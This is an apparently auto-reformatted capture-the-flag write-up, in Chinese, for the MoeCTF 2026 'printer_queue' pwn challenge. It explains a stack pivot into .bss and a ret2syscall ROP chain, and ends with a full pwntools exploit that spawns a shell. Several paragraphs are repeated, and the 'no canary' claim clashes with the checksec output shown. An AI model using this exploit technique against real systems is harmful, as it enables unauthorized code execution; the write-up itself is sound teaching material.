# 自助打印机 - WriteUp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-03C3B3F9AC895FA1`
> Repository: XDSEC/MoeCTF_2026
> Original path: writeups/jcshan709/writeup/printer_queue.md
> Source: https://github.com/XDSEC/MoeCTF_2026/blob/2142bcfa264b78022aeb44c6eb187a6e2956c071/writeups/jcshan709/writeup/printer_queue.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `ret2libc`
**Platform:** MoeCTF 2026
**Difficulty:** 

## Description

拿到手先checksec一下： 反编译一下，发现代码的逻辑如下： 1. 读取2个字节作为长度 $len$（小端序） 2. 读取 $len$ 字节，存入 .bss 段的 $printer\_queue$ 中 3. 调用confirm_print_job：读取 $40$ 字节，存在栈帧上的 $16$ 字节变量中（rbp-10h） 以上过程中没有canary检查机制。

## Concept

拿到手先checksec一下： 反编译一下，发现代码的逻辑如下： 1. 读取2个字节作为长度 $len$（小端序） 2. 读取 $len$ 字节，存入 .bss 段的 $printer\_queue$ 中 3. 调用confirm_print_job：读取 $40$ 字节，存在栈帧上的 $16$ 字节变量中（rbp-10h） 以上过程中没有canary检查机制。

## Objective

Reproduce the documented solution for 自助打印机 - WriteUp and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 初步检查
- leave`指令与函数尾声
- leave`指令与函数尾声 (command 2)
- 输入 #1

## Tools

python, pwntools, checksec, file

## Phases

### analysis: 初步检查

拿到手先checksec一下： 反编译一下，发现代码的逻辑如下： 1. 读取2个字节作为长度 $len$（小端序） 2. 读取 $len$ 字节，存入 .bss 段的 $printer\_queue$ 中 3. 调用confirm_print_job：读取 $40$ 字节，存在栈帧上的 $16$ 字节变量中（rbp-10h） 以上过程中没有canary检查机制。

```bash
checksec --file=printer_queue
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified       Fortifiable     FILE
Partial RELRO   Canary found      NX enabled    No PIE          No RPATH   No RUNPATH   2004 Symbols      No    0               0               printer_queue
```

### analysis: `leave`指令与函数尾声

在函数主体执行完毕后，函数有义务恢复至调用前的栈帧，这就是函数尾声的作用。 函数尾声一般由两条指令组成： 图解 leave 图解 ret

```asm
leave   // 恢复栈帧
ret     // 跳转回caller
```

### analysis: `leave`指令与函数尾声 (command 2)

在函数主体执行完毕后，函数有义务恢复至调用前的栈帧，这就是函数尾声的作用。 函数尾声一般由两条指令组成： 图解 leave 图解 ret

```asm
mov rsp, rbp    // 回收分配的栈帧
pop rbp         // 恢复至旧rbp，此时rsp指向call压入的返回地址
```

### analysis: 输入 #1

通过实际测试发现，靶机上使用了 busybox，因此使用 execve 时必须设置正确的*argv*和*envp*，我们可以在第一段输入的数据的前一段构造符合要求的指针数组传给execve： 接下来是构造ROP链，目标为： 构造 ret2syscall 的ROP链：

```c
char argv[2][] = {"sh", NULL};
// syscall 0x3B
execve("/bin/sh", argv, NULL);
```

### analysis: 输入 #2

第二段便是简单的栈溢出ROP，先将缓冲区用垃圾数据填满，再覆盖目标位置，即 queue_addr - 8 处（因为第二次leave; ret后，rsp会指向old_rbp+8处）

```python
payload2  = b'A' * 16
payload2 += p64(queue_addr + 32)
payload2 += p64(leaveret)
payload2 += p64(leaveret)
```

### exploitation: 最终 Exploit 脚本

200pts 到手！

```python
# 栈迁移
# syscall 0x3b: execve(filename, argv, envp)
# execve("/bin/sh", "sh", 0)

from pwn import *
context(os='linux', arch='amd64')

port = 0
r = remote('localhost', port) if port != 0 else process("./printer_queue")

queue_addr = 0x4A9A80
syscall = 0x401324      # syscall
raxret = 0x42149b       # pop rax; ret
rdxsyscall = 0x41f83b   # mov rdx, rbx; syscall
rbxret = 0x471a77       # pop rbx; ret
leaveret = 0x401876     # leave; ret
rdiret = 0x432e48       # pop rdi; ret
rsiret = 0x402b86       # pop rsi; ret
ret = 0x40101a          # ret

payload2 = b'A' * 16 + p64(queue_addr + 32) + p64(leaveret) + p64(leaveret)
payload1 = b'/bin/sh\0'             # +00
payload1 += p64(0)                  # +08
payload1 += p64(queue_addr + 32)    # +10
payload1 += p64(0)                  # +18
payload1 += b'sh\0\0\0\0\0\0'       # +20
payload1 += p64(raxret) + p64(0x3b) + p64(rdiret) + p64(queue_addr) + p64(rsiret) + p64(queue_addr + 16) + p64(rbxret) + p64(0) + p64(rdxsyscall)

r.sendafter(b'[printer] Send print queue data:\n', len(payload1).to_bytes(2, 'little'))
r.send(payload1)
r.sendafter(b'[printer] Confirm the print job with a 40-byte ticket:\n', payload2)

r.interactive()
```

### exploitation: 最终 Exploit 脚本 (command 2)

200pts 到手！

```bash
cat /flag
<REDACTED_FLAG>
```

## Source

- Repository: `XDSEC/MoeCTF_2026`
- Path: `writeups/jcshan709/writeup/printer_queue.md`
- Commit: `2142bcfa264b78022aeb44c6eb187a6e2956c071`
- URL: https://github.com/XDSEC/MoeCTF_2026/blob/2142bcfa264b78022aeb44c6eb187a6e2956c071/writeups/jcshan709/writeup/printer_queue.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
